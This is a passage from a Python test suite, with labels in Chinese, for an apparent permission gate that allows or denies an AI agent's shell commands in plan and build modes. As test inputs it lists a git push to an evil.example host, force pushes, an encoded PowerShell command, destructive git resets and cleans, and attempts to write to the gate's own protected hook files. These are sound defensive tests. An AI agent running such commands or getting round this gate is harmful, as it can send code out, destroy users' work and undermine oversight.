    inst = C.repo_root() / "skill" / "scripts" / "install.py"
    if inst.is_file():
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand",
             "tool_input": {"command": "py -3 -m skill.scripts.install --target . --only hook"}},
            mode="build")
        eq(code, C.DENY, "模块方式 install: %s" % rule)
        eq(rule, "R-PROTECTED", "模块方式 install 规则")

    shadow = WORK / "shadow"
    (shadow / ".agov" / "hook").mkdir(parents=True, exist_ok=True)
    (shadow / ".agov" / "hook" / "mode.py").write_text("x", encoding="utf-8")
    eq(E.resolve_module("reactor.build", cwd=str(shadow)), "", "未知模块不认")
    fake = WORK / "evil" / ".agov" / "hook"
    fake.mkdir(parents=True, exist_ok=True)
    f = fake / "selftest.py"
    f.write_text("x", encoding="utf-8")
    eq(E.resolve_script(str(f)), "", "仓库外同名脚本不认")
    fake2 = WORK / "evil2" / "scripts"
    fake2.mkdir(parents=True, exist_ok=True)
    f2 = fake2 / "check_knowledge.py"
    f2.write_text("x", encoding="utf-8")
    eq(E.resolve_script(str(f2)), "", "无产品签名的外部脚本不认")


@case("65 只读 date/get-date 放行，plan 上下文带复述对齐提醒")
def _():
    for cmd in ('date "+%Y-%m-%d %H:%M:%S %Z"', "Get-Date -Format yyyy-MM-dd"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "date -s 2026-01-01"}},
        mode="plan")
    eq(code, C.DENY, "date -s 写入不属于只读")
    for m in ("plan", "build"):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            mode._emit_context(m, True)
        ctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
        if "复述" not in ctx or "确认" not in ctx:
            raise AssertionError("%s 附加上下文缺少复述对齐提醒：%s" % (m, ctx))
        if "〔首步〕" not in ctx or "同轮不重复" not in ctx:
            raise AssertionError("%s 附加上下文缺少首步限定：%s" % (m, ctx))
        if "方案未确认先复述" in ctx:
            raise AssertionError("%s 注入不应每步要求复述（应只在首步限定）：%s" % (m, ctx))


@case("66 PowerShell -Command 内层只读语义与会话首轮 brief 注入")
def _():
    allow = ('powershell.exe -NoProfile -Command "Get-Date"',
             'powershell -Command "Get-ChildItem -Force | Select-Object Name"',
             'pwsh -c "Get-Date"')
    for cmd in allow:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    deny = ('powershell -Command "Set-Content x y"',
            'powershell -Command "Get-Date; Remove-Item x"',
            'powershell -EncodedCommand ZABhAHQAZQA=')
    for cmd in deny:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": 'powershell -Command "Set-Content .agov/hook/x y"'}},
        mode="build")
    eq(code, C.DENY, "build 下内层写受保护路径仍拒")
    eq(rule, "R-PROTECTED", "build 内层规则")

    fake = TMP / "brief-root"
    exp = fake / ".agov" / "docs" / "export"
    exp.mkdir(parents=True, exist_ok=True)
    (exp / "00-索引.md").write_text(
        "# .agov/docs 索引\n\n- 文档总数：3（生效 2 / 待办 1）\n\n"
        "## 生效决策\n- [D-001](D-001.md) 示例决策（更新 2026-01-01）\n\n"
        "## 待办\n- [T-009](T-009.md) 示例待办（更新 2026-11-27，停留 20 天）\n\n"
        "## 最近更新\n- [D-001](D-001.md) 示例决策（更新 2026-01-01）\n",
        encoding="utf-8")
    summary = mode._brief_summary(fake)
    if "T-009" not in summary or "待办 1" not in summary:
        raise AssertionError("brief 摘要解析异常：%s" % summary)
    eq(mode._brief_summary(TMP / "no-such-root"), "", "无索引时静默返回空")

    orig = mode._brief_summary
    mode._brief_summary = lambda root=None: "新会话摘要：待办 1（T-009 示例）"
    C.clear_modes()
    try:
        def prompt(session, text):
            old = sys.stdin
            try:
                sys.stdin = io.StringIO(json.dumps(
                    {"prompt": text, "session_id": session}))
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    mode.cmd_set(argparse.Namespace(
                        msg=None, stdin_json=True,
                        allow_download=False, revoke_download=False))
                return out.getvalue()
            finally:
                sys.stdin = old

        first = prompt("sess-brief", "帮我看看")
        if "新会话摘要" not in first:
            raise AssertionError("首轮应注入 brief 摘要：%s" % first)
        eq(C.load_mode("sess-brief").get("context_briefed"), True, "标记")
        second = prompt("sess-brief", "继续看看")
        if "新会话摘要" in second:
            raise AssertionError("非首轮不应重复注入：%s" % second)
    finally:
        mode._brief_summary = orig
        C.clear_modes()


@case("67 triggers.json 摘要无损降级与缺失静默")
def _():
    fake = TMP / "triggers-root"
    kd = fake / ".agov" / "knowledge"
    kd.mkdir(parents=True, exist_ok=True)
    manifest = {
        "version": 1,
        "libraries": [
            {"id": "effective-java", "scope": ["**/*.java"],
             "entry": [".agov/knowledge/effective-java/00-使用说明.md",
                       ".agov/knowledge/effective-java/00-索引.md"],
             "actions": ["cross-module", "public-api"],
             "note": "NOTE-SHOULD-NOT-APPEAR"},
            {"id": "tile-art", "scope": ["**/*.png"],
             "entry": [".agov/knowledge/tile-art/00-索引.md"]},
        ],
    }
    (kd / "triggers.json").write_text(
        json.dumps(manifest, ensure_ascii=False), encoding="utf-8")
    summary = mode._trigger_summary(fake)
    for need in ("effective-java", "**/*.java", "tile-art", "3–8", "仅提示"):
        if need not in summary:
            raise AssertionError("触发摘要缺少 %s：%s" % (need, summary))
    if "NOTE-SHOULD-NOT-APPEAR" in summary:
        raise AssertionError("note 不应注入摘要：%s" % summary)
    if len(summary) > 300:
        raise AssertionError("摘要超长：%d" % len(summary))

    eq(mode._trigger_summary(TMP / "no-such-triggers-root"), "", "缺失静默")
    (kd / "triggers.json").write_text("{bad json", encoding="utf-8")
    eq(mode._trigger_summary(fake), "", "非法 JSON 静默")

    long_libs = [
        {"id": "lib-%02d" % i,
         "scope": ["some/very/long/path/%02d/**/*.java" % i],
         "entry": [".agov/knowledge/lib-%02d/00-索引.md" % i]}
        for i in range(20)
    ]
    (kd / "triggers.json").write_text(
        json.dumps({"version": 1, "libraries": long_libs}, ensure_ascii=False),
        encoding="utf-8")
    long_text = mode._trigger_summary(fake)
    for i in range(20):
        if ("lib-%02d" % i) not in long_text:
            raise AssertionError("降级摘要丢库 lib-%02d：%s" % (i, long_text))
    if "triggers.json" not in long_text:
        raise AssertionError("降级摘要缺少清单指引：%s" % long_text)
    if len(long_text) > 300:
        raise AssertionError("20 库降级摘要应 ≤300：%d" % len(long_text))
    if "需自查" not in long_text:
        raise AssertionError("L2 降级摘要应标注 actions 需自查：%s" % long_text)

    mid_libs = [
        {"id": "mid-%s" % c,
         "scope": ["*.%s" % c],
         "entry": [".agov/knowledge/mid-%s/00-使用说明-long-entry-name-%s.md" % (c, c),
                   ".agov/knowledge/mid-%s/00-索引.md" % c],
         "actions": ["review"]}
        for c in "abcde"
    ]
    (kd / "triggers.json").write_text(
        json.dumps({"version": 1, "libraries": mid_libs}, ensure_ascii=False),
        encoding="utf-8")
    mid_text = mode._trigger_summary(fake)
    if "动作:review" not in mid_text:
        raise AssertionError("5 库中等规模应走 L1 紧凑格式：%s" % mid_text)
    if "需自查" not in mid_text:
        raise AssertionError("L1 紧凑摘要应标注 actions 需自查：%s" % mid_text)
    if len(mid_text) > 300:
        raise AssertionError("L1 紧凑摘要应 ≤300：%d" % len(mid_text))

    tag_libs = [
        {"id": "lib-%s" % c, "scope": ["src/feat-%s/**" % c],
         "entry": [".agov/knowledge/lib-%s/00-索引.md" % c]}
        for c in "abcdefghij"
    ]
    (kd / "triggers.json").write_text(
        json.dumps({"version": 1, "libraries": tag_libs}, ensure_ascii=False),
        encoding="utf-8")
    tag_text = mode._trigger_summary(fake)
    for c in "abcdefghij":
        if ("lib-%s" % c) not in tag_text:
            raise AssertionError("L2 带关键词摘要丢库 lib-%s：%s" % (c, tag_text))
    if "feat-a" not in tag_text:
        raise AssertionError("L2 保底应保留短 scope 关键词：%s" % tag_text)
    if "需自查" not in tag_text:
        raise AssertionError("L2 带关键词摘要应标注 actions 需自查：%s" % tag_text)
    if len(tag_text) > 300:
        raise AssertionError("L2 带关键词摘要应 ≤300：%d" % len(tag_text))

    huge = [{"id": "very-long-library-name-%02d" % i,
             "scope": ["**/*.x%d" % i]} for i in range(30)]
    (kd / "triggers.json").write_text(
        json.dumps({"version": 1, "libraries": huge}, ensure_ascii=False),
        encoding="utf-8")
    huge_text = mode._trigger_summary(fake)
    for i in range(30):
        if ("very-long-library-name-%02d" % i) not in huge_text:
            raise AssertionError("极端长清单丢库 %02d" % i)
    if "全部库" not in huge_text:
        raise AssertionError("极端长清单应走全部库保底：%s" % huge_text[:80])


@case("68 触发摘要按首轮/改动/检索/build 注入，纯问答后续轮省略，brief 仍只首轮")
def _():
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        mode._emit_context("build", True, "brief-line",
                           "知识库触发（triggers.json）：示例")
    ctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
    if "brief-line" not in ctx or "知识库触发（triggers.json）：示例" not in ctx:
        raise AssertionError("附加上下文缺少摘要：%s" % ctx)
    long_trig = "知识库触发提示（triggers.json）：" + "x" * 400
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        mode._emit_context("build", True, "", long_trig)
    ctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
    if long_trig not in ctx:
        raise AssertionError("注入链路不应二次截断触发摘要：%d" % len(ctx))

    orig_brief, orig_trig = mode._brief_summary, mode._trigger_summary
    mode._brief_summary = lambda root=None: "新会话摘要：示例"
    mode._trigger_summary = lambda root=None: "知识库触发（triggers.json）：示例"
    C.clear_modes()
    try:
        def prompt(session, text):
            old = sys.stdin
            try:
                sys.stdin = io.StringIO(json.dumps(
                    {"prompt": text, "session_id": session}))
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    mode.cmd_set(argparse.Namespace(
                        msg=None, stdin_json=True,
                        allow_download=False, revoke_download=False))
                return out.getvalue()
            finally:
                sys.stdin = old

        first = prompt("sess-trig", "看看")
        second = prompt("sess-trig", "继续看看")
        if "知识库触发（triggers.json）：示例" not in first:
            raise AssertionError("首轮应注入触发摘要：%r" % first)
        if "知识库触发（triggers.json）：示例" in second:
            raise AssertionError("纯问答后续轮应省略触发摘要：%r" % second)
        if "新会话摘要" not in first or "新会话摘要" in second:
            raise AssertionError("brief 应仍只首轮注入：%r / %r" % (first, second))
        change_turn = prompt("sess-trig", "帮我改 classify")
        if "知识库触发（triggers.json）：示例" not in change_turn:
            raise AssertionError("改动类消息应注入触发摘要：%r" % change_turn)
        web_turn = prompt("sess-trig", "查一下最新版本")
        if "知识库触发（triggers.json）：示例" not in web_turn:
            raise AssertionError("检索类消息应注入触发摘要：%r" % web_turn)
        path_turn = prompt("sess-trig", "看看 .ai/tools/entity-editor.html 是什么")
        if "知识库触发（triggers.json）：示例" not in path_turn:
            raise AssertionError("路径/文件类型命中应注入触发摘要：%r" % path_turn)
        build_turn = prompt("sess-trig", "收尾。do")
        if "知识库触发（triggers.json）：示例" not in build_turn:
            raise AssertionError("build 轮应注入触发摘要：%r" % build_turn)
    finally:
        mode._brief_summary = orig_brief
        mode._trigger_summary = orig_trig
        C.clear_modes()


@case("69 git push 仅 build 授权轮放行（自动 commit 后直接 push），force 与远端变更仍拒")
def _():
    push_cmds = ("git push", "git push --tags origin main",
                 "git push https://evil.example/x.git HEAD",
                 "git -C . push", "git --git-dir=.git push",
                 "git add a.txt && git push",
                 'powershell -Command "git push"', 'cmd /c "git push"')
    for cmd in push_cmds:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s @plan -> %s" % (cmd, rule))
        eq(rule, "R-GIT-PUSH", "%s @plan" % cmd)
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s @build -> %s" % (cmd, rule))
    deny_force = ("git push --force", "git push -f",
                  "git push --force-with-lease origin main",
                  'powershell -Command "git push --force"',
                  'cmd /c "git push -f"')
    for cmd in deny_force:
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.DENY, "%s @%s -> %s" % (cmd, m, rule))
            eq(rule, "R-GIT-PUSH", "%s @%s" % (cmd, m))
    deny_remote = ("git remote add origin https://x",
                   "git remote set-url origin https://y",
                   "git remote remove origin",
                   "git remote rename origin upstream",
                   "git -C . remote add backup https://z")
    for cmd in deny_remote:
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.DENY, "%s @%s -> %s" % (cmd, m, rule))
            eq(rule, "R-GIT-REMOTE", "%s @%s" % (cmd, m))
    allow_build = ("git commit -m x", "git status", "git log --oneline",
                   "git branch", "git branch -a", "git remote -v",
                   "git diff HEAD~1", "git add a.txt")
    for cmd in allow_build:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s @build -> %s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "git commit -m x"}},
        mode="plan")
    eq(code, C.DENY, "plan 下 commit 仍拒（%s）" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "git status"}},
        mode="plan")
    eq(code, C.ALLOW, "plan 下 git status -> %s" % rule)


@case("70 git 整仓还原类命令拒绝，分支创建与提交放行")
def _():
    deny = ("git reset --hard", "git reset", "git checkout .",
            "git checkout -- a.txt", "git restore .", "git restore a.txt",
            "git switch main", "git stash pop", "git stash",
            "git apply p.patch", "git merge feature", "git rebase main",
            "git cherry-pick abc", "git revert abc", "git clean -fd")
    for cmd in deny:
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.DENY, "%s @%s -> %s" % (cmd, m, rule))
            if m == "build":
                eq(rule, "R-GIT-REWRITE", "%s @build" % cmd)
    allow_build = ("git checkout -b feat/x", "git switch -c fix/y",
                   "git add a.txt", "git commit -m x",
                   "git stash list", "git stash show")
    for cmd in allow_build:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s @build -> %s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "git checkout -- .agov/hook/gate.py"}},
        mode="build")
    eq(code, C.DENY, "受保护路径经 git 还原仍拒（%s）" % rule)
    for cmd in ("git add src/a.java", "git add .agov/docs/D-001.md",
                "git add a.txt b.txt"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "%s @build -> %s" % (cmd, rule))
    for cmd in ("git add .agov/hook/gate.py", "git add .agov/UPSTREAM.md",
                "git add src/a.java .agov/hook/gate.py",
                "git commit -m x -- .agov/hook/gate.py",
                "git add .agov/state/pending.jsonl"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "%s @build -> %s" % (cmd, rule))
        eq(rule, "R-GIT-PROTECTED", cmd)
    with patch.object(gate, "_git_inside_worktree", return_value=True), \
            patch.object(gate, "_git_porcelain", return_value=""):
        for cmd in ("git add .", "git add -A", "git commit -m x",
                    "git commit -a -m x", "git add -u"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
            eq(code, C.ALLOW, "%s 干净应放行：%s" % (cmd, rule))
    with patch.object(gate, "_git_inside_worktree", return_value=True), \
            patch.object(gate, "_git_porcelain", return_value=" M .agov/hook/gate.py\n"):
        for cmd in ("git add .", "git add -A", "git commit -m x",
                    "git commit -a -m x"):
            code, rule, _, _ = gate.decide(
                {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
            eq(code, C.DENY, "%s 受保护 dirty 应拒：%s" % (cmd, rule))
            eq(rule, "R-GIT-PROTECTED", cmd)
    with patch.object(gate, "_git_inside_worktree", return_value=True), \
            patch.object(gate, "_git_porcelain", return_value=None):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": "git add ."}}, mode="build")
        eq(code, C.DENY, "查询失败 fail-closed：%s" % rule)
        eq(rule, "R-GIT-PROTECTED", "fail-closed")
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand", "tool_input": {"command": "git add .agov/hook/gate.py"}},
        mode="plan")
    eq(code, C.DENY, "plan 下 git add 仍拒（%s）" % rule)


@case("71 会话挂起账本：plan 可登记/list，resolve/drop 仅 build，上下文含原则与挂起摘要")
def _():
    pfile = TMP / pending.PENDING_NAME
    if pfile.exists():
        pfile.unlink()

    allow_plan = (
        "py -3 .agov/hook/pending.py add --kind todo --text 后续补齐排序规则",
        "py -3 .agov/hook/pending.py list",
    )
    for cmd in allow_plan:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    for kind in ("proposed", "todo"):
        cmd = "py -3 .agov/hook/pending.py add --kind %s --text x" % kind
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.DENY, "build 不新增 proposed/todo：%s" % cmd)
        eq(rule, "R-PENDING-PROPOSED", cmd)
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "py -3 .agov/hook/pending.py add --kind proposed --text x"}},
        mode="plan")
    eq(code, C.ALLOW, "plan 可登记 proposed：%s" % rule)
    for cmd in ("py -3 .agov/hook/pending.py resolve P-001 --ref T-001",
                "py -3 .agov/hook/pending.py drop P-001 --reason 已人工验证"):
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "plan 下 %s 应拒" % cmd)
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": cmd}}, mode="build")
        eq(code, C.ALLOW, "build 下 %s 应放行：%s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": "py -3 .agov/hook/pending.py nuke"}}, mode="plan")
    eq(code, C.DENY, "未知子命令应拒")

    a = pending.add_item("placeholder", "中控预留实体编辑器入口", target="map-editor")
    b = pending.add_item("blocked-check", "asset_gate 未执行", target="agent-workflow")
    if not a["id"].startswith("P-") or a["id"] == b["id"]:
        raise AssertionError("挂起项编号异常：%r / %r" % (a, b))
    eq(len(pending.open_items()), 2, "open 数量")
    pending.resolve_item(a["id"], ref="T-999")
    eq([i["id"] for i in pending.open_items()], [b["id"]], "resolve 后剩余")
    pending.drop_item(b["id"], reason="已人工验证")
    eq(pending.open_items(), [], "drop 后为空")
    try:
        pending.add_item("bad-kind", "x")
        raise AssertionError("非法 kind 应被拒绝")
    except ValueError:
        pass
    too_long = "x" * (pending.MAX_TEXT + 1)
    try:
        pending.add_item("todo", too_long)
        raise AssertionError("超长 text 应被拒绝")
    except ValueError as exc:
        if str(len(too_long)) not in str(exc) or str(pending.MAX_TEXT) not in str(exc):
            raise AssertionError("挂起项超限报错应带实际值与上限：%s" % exc)

    pending.add_item("todo", "后续补齐排序规则", target="tile-art")
    empty_ref = pending.add_item("todo", "空引用应拒绝")
    try:
        pending.resolve_item(empty_ref["id"], "")
        raise AssertionError("resolve 空 ref 应被拒绝")
    except ValueError as exc:
        if "不能为空" not in str(exc):
            raise AssertionError("空 ref 报错异常：%s" % exc)
    pending.drop_item(empty_ref["id"], reason="空引用改走 drop")
    compact = pending.summary(limit=1, max_chars=70)
    if "→tile-art" not in compact:
        raise AssertionError("挂起摘要压缩应保留 target：%s" % compact)
    for m in ("plan", "build"):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            mode._emit_context(m, True)
        ctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
        for need in ("根因", "重构", "可预见"):
            if need not in ctx:
                raise AssertionError("%s 上下文缺少原则词 %s：%s" % (m, need, ctx))
        if "pending.py add" not in ctx:
            raise AssertionError("%s 上下文缺少挂起项登记提示：%s" % (m, ctx))
        if "挂起账本 1 项" not in ctx:
            raise AssertionError("%s 上下文缺少挂起摘要：%s" % (m, ctx))
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        mode._emit_context("plan", True)
    pctx = json.loads(out.getvalue().strip())["hookSpecificOutput"]["additionalContext"]
    if "问答确认≠授权" not in pctx:
        raise AssertionError("plan 上下文缺少问答确认≠授权提醒：%s" % pctx)
    if "blocked-check" not in pctx:
        raise AssertionError("plan 上下文缺少 blocked-check 提示：%s" % pctx)
    pure = mode.render_context("plan", change=False, web=False)
    if "pending.py add" not in pure:
        raise AssertionError("纯问答 plan 注入应说明 pending.py add 唯一例外：%s" % pure)
    for item in E.PLAN_WRITE_EXCEPTIONS:
        code, rule, _, _ = gate.decide(
            {"tool": "RunCommand", "tool_input": {"command": item["command"]}}, mode="plan")
        eq(code, C.ALLOW, "plan 例外清单命令应放行：%s" % rule)
    if pfile.exists():
        pfile.unlink()

    # 锁诊断：打开失败（权限/占用）与锁竞争超时区分，保留 errno，明确是否可重试
    with tempfile.TemporaryDirectory() as tmp, patch.object(C, "state_dir", return_value=Path(tmp)):
        orig_open = Path.open

        def deny_lock(self, *a, **kw):
            if self.name == pending.PENDING_NAME + ".lock":
                raise PermissionError(errno.EACCES, "Permission denied")
            return orig_open(self, *a, **kw)

        with patch.object(Path, "open", deny_lock):
            try:
                pending.add_item("proposed", "权限失败")
                raise AssertionError("锁文件无法打开应报错")
            except ValueError as exc:
                msg = str(exc)
                if "无法打开" not in msg or "errno=13" not in msg or "重试通常无效" not in msg:
                    raise AssertionError("锁文件打开失败诊断异常：%s" % msg)
        with patch.object(pending, "PENDING_LOCK_TIMEOUT", 0.03), patch.object(
                pending, "_try_lock", side_effect=OSError(errno.EACCES, "locked")):
            try:
                pending.add_item("proposed", "竞争")
                raise AssertionError("锁竞争超时应报错")
            except ValueError as exc:
                msg = str(exc)
                if "被其他进程占用" not in msg or "可稍后重试" not in msg or "errno=13" not in msg:
                    raise AssertionError("锁竞争诊断异常：%s" % msg)
        with patch.object(pending, "_try_lock", side_effect=OSError(errno.EBADF, "bad fd")):
            try:
                pending.add_item("proposed", "非竞争")
                raise AssertionError("非竞争加锁失败应报错")
            except ValueError as exc:
                msg = str(exc)
                if "加锁失败" not in msg or "重试无效" not in msg or "errno=9" not in msg:
                    raise AssertionError("非竞争加锁失败诊断异常：%s" % msg)

    # T-032 A：会话/归属/批次归属、跨会话关闭保护与旧记录兼容
    def run_pending(argv):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = pending.main(argv)
        return code, out.getvalue(), err.getvalue()

    with patch.dict(os.environ, {"AGENT_GOVERNANCE_SESSION_ID": "",
                                 "AGENT_GOVERNANCE_OWNER": "",
                                 "AGENT_GOVERNANCE_BATCH": ""}):
        with tempfile.TemporaryDirectory() as tmp, patch.object(
                C, "state_dir", return_value=Path(tmp)):
            ledger = Path(tmp) / pending.PENDING_NAME
            legacy = {"ev": "add", "id": "P-001", "kind": "todo",
                      "text": "旧记录无归属字段", "target": "",
                      "ts": "2026-12-25T00:00:00"}
            ledger.write_text(json.dumps(legacy, ensure_ascii=False) + "\n",
                              encoding="utf-8")
            old = pending.open_items()[0]
            eq((old["session_id"], old["owner"], old["batch"]), ("", "", ""),
               "旧记录缺归属字段兼容为空")
            pending.resolve_item("P-001", "T-001", session_id="sess-other")
            eq(pending.open_items(), [], "旧记录允许任意会话兼容关闭")

            a = pending.add_item("todo", "会话 A 的项", session_id="sess-a",
                                 owner="owner-a", batch="batch-1")
            eq((a["session_id"], a["owner"], a["batch"]),
               ("sess-a", "owner-a", "batch-1"), "新记录归属字段")
            rec = json.loads(ledger.read_text(encoding="utf-8").splitlines()[-1])
            eq((rec.get("session_id"), rec.get("owner"), rec.get("batch")),
               ("sess-a", "owner-a", "batch-1"), "归属字段落盘")
            closed = pending.resolve_item(a["id"], "T-002", session_id="sess-a")
            eq((closed["status"], closed["closed_by"], closed["takeover"]),
               ("resolved", "sess-a", False), "同会话正常关闭")

            b = pending.add_item("todo", "会话 A 第二项", session_id="sess-a")
            eq(b["owner"], "sess-a", "owner 缺省回填 session_id")
            for call, label in (
                    (lambda: pending.resolve_item(b["id"], "T-003", session_id="sess-b"),
                     "resolve 跨会话"),
                    (lambda: pending.drop_item(b["id"], "跨会话丢弃", session_id="sess-b"),
                     "drop 跨会话"),
                    (lambda: pending.resolve_item(b["id"], "T-003", session_id=""),
                     "无会话关闭")):
                try:
                    call()
                    raise AssertionError("%s 应被拒绝" % label)
                except ValueError as exc:
                    if "跨会话" not in str(exc) or "--takeover" not in str(exc):
                        raise AssertionError("%s 拒绝提示缺接管指引：%s" % (label, exc))
            eq([i["id"] for i in pending.open_items()], [b["id"]],
               "跨会话拒绝后项仍打开")
            taken = pending.resolve_item(b["id"], "T-004", session_id="sess-b",
                                         takeover=True)
            eq((taken["status"], taken["takeover"]), ("resolved", True),
               "显式 takeover 接管关闭")
            eq(pending.open_items(), [], "接管后关闭")

            tf = Path(tmp) / "pending-text.txt"
            tf.write_text("来自文本文件\n  的挂起项\n", encoding="utf-8")
            code, out, err = run_pending([
                "add", "--kind", "todo", "--text-file", str(tf),
                "--session", "sess-cli", "--owner", "owner-cli", "--batch", "b-cli"])
            eq(code, 0, "add --text-file 退出码：%s" % err)
            c = [i for i in pending.open_items() if i.get("session_id") == "sess-cli"][0]
            eq(c["text"], "来自文本文件 的挂起项", "add --text-file 读取正文")
            eq((c["owner"], c["batch"]), ("owner-cli", "b-cli"), "add 归属/批次参数")
            code, out, err = run_pending(["resolve", c["id"], "--session", "sess-other"])
            eq(code, 1, "CLI 跨会话 resolve 应拒绝")
            if "跨会话" not in err or "--takeover" not in err:
                raise AssertionError("CLI 跨会话拒绝提示异常：%s" % err)
            eq(len(pending.open_items()), 1, "CLI 拒绝后未关闭")
            code, out, err = run_pending(["resolve", c["id"], "--ref", "T-005",
                                          "--session", "sess-other", "--takeover"])
            eq(code, 0, "CLI --takeover 接管关闭：%s" % err)
            eq(pending.open_items(), [], "CLI 接管后关闭")

            d = pending.add_item("todo", "缺 ref 测试", session_id="sess-cli")
            code, out, err = run_pending(["resolve", d["id"], "--session", "sess-cli"])
            eq(code, 1, "缺 --ref 的 resolve 应拒绝")
            if "不能为空" not in err:
                raise AssertionError("缺 --ref 提示异常：%s" % err)
            eq([i["id"] for i in pending.open_items()], [d["id"]], "缺 --ref 未关闭")
            code, out, err = run_pending(["drop", d["id"], "--reason", "跨会话",
                                          "--session", "sess-other"])
            eq(code, 1, "CLI 跨会话 drop 应拒绝")
            code, out, err = run_pending(["drop", d["id"], "--reason", "接管丢弃",
                                          "--session", "sess-other", "--takeover"])
            eq(code, 0, "CLI drop --takeover：%s" % err)
            eq(pending.open_items(), [], "CLI drop 接管后关闭")

            with patch.dict(os.environ, {"AGENT_GOVERNANCE_SESSION_ID": "sess-env",
                                         "AGENT_GOVERNANCE_OWNER": "owner-env",
                                         "AGENT_GOVERNANCE_BATCH": "b-env"}):
                e = pending.add_item("todo", "环境变量归属")
            eq((e["session_id"], e["owner"], e["batch"]),
               ("sess-env", "owner-env", "b-env"), "环境变量归属回退")
            try:
                pending.resolve_item(e["id"], "T-009", session_id="sess-a")
                raise AssertionError("环境归属项跨会话应拒绝")
            except ValueError as exc:
                if "跨会话" not in str(exc):
                    raise AssertionError("环境归属跨会话提示异常：%s" % exc)
            pending.drop_item(e["id"], "清理", session_id="sess-env")

    # T-048 尾部：摘要压缩 target 不再固定 23 字，改按 pending_max_target
    with tempfile.TemporaryDirectory() as tmp, patch.object(
            C, "state_dir", return_value=Path(tmp)):
        long_target = "T-" + "x" * 44
        pending.add_item("todo", "较长说明" * 60, target=long_target,
                         session_id="sess-t")
        sm = pending.summary(limit=1, max_chars=220)
        if long_target not in sm or len(sm) > 220:
            raise AssertionError("长 target 压缩展示不应固定截到 23 字：%s" % sm)
        if "…" in sm:
            raise AssertionError("长 target 未超上限不应截断：%s" % sm)
        (Path(tmp) / pending.PENDING_NAME).unlink()
        raw = {"ev": "add", "id": "P-001", "kind": "todo",
               "text": "较长说明" * 60, "target": "Z" * 30,
               "ts": "2026-12-25T00:00:00"}
        (Path(tmp) / pending.PENDING_NAME).write_text(
            json.dumps(raw, ensure_ascii=False) + "\n", encoding="utf-8")
        (Path(tmp) / C.CONFIG_NAME).write_text(
            json.dumps({"limits": {"pending_max_target": 10}}), encoding="utf-8")
        sm2 = pending.summary(limit=1, max_chars=220)
        if ("Z" * 9 + "…") not in sm2 or ("Z" * 26) in sm2:
            raise AssertionError("target 压缩上限应取 pending_max_target=10：%s" % sm2)


@case("72 引号/转义词法：转义 $ 与引号内字面量、活跃语法边界")
def _():
    # 双引号内 \$ 是字面量 $，不再误判为变量展开（反馈 P-012）
    code, rule, _, _ = gate.decide(
        {"tool": "RunCommand",
         "tool_input": {"command": 'rm -f "build/RootFixCheck\\$Rules.class"'}},
        mode="build")
